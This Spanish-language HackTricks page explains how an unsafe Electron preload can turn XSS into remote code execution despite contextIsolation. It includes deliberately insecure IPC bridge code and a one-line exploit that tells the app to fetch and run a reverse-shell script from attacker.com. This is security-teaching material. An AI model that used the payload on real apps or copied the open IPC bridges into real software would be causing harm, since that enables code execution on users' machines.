# RCE de Electron con contextIsolation mediante IPC

{{#include ../../banners/hacktricks-training.md}}

El aislamiento de contexto no hace que un puente preload inseguro sea seguro. Si un preload expone IPC privilegiado al contenido del renderer, un XSS o un renderer comprometido puede llamar a ese puente; la RCE depende entonces de la validación y las capacidades del handler correspondiente del proceso principal. Electron recomienda exponer un método limitado por operación, validar los emisores de IPC y no exponer nunca primitivas IPC sin restricciones.<sup>[[3]](#references)[[4]](#references)</sup>

**La mayoría de estos ejemplos se tomaron de aquí** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Consulta el video para obtener más información.<sup>[[1]](#references)</sup>

## Ejemplo 0

Ejemplo de [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (en esas diapositivas tienes el ejemplo completo de cómo se aprovechó un XSS para conseguir RCE en MS Teams; este es solo un ejemplo muy básico):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## Ejemplo 1

Observa cómo `main.js` escucha `getUpdate` y **descarga y ejecuta cualquier URL** que se le pase.\
Observa también cómo `preload.js` **expone cualquier evento IPC** del proceso principal.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## Ejemplo 2

Si el preload expone `shell.openExternal` sin validar el esquema ni el destino, una entrada controlada por el renderer puede iniciar manejadores externos registrados. Que esto permita ejecutar código depende de la plataforma, los manejadores instalados, el esquema y la versión de Electron; restríngelo a una lista de permitidos explícita de destinos `https:` esperados.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## Ejemplo 3

Si el preload expone comunicación sin restricciones con el proceso principal, un XSS puede enviar nombres de canal y datos arbitrarios. El impacto depende de los handlers IPC registrados y de sus comprobaciones de autorización.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Hackeando aplicaciones de escritorio modernas con XSS y RCE: taller](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Cómo hackeé Microsoft Teams y conseguí $150,000 en Pwn2Own](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — Lista de verificación de seguridad](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Aislamiento de contexto y exposición segura de API](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
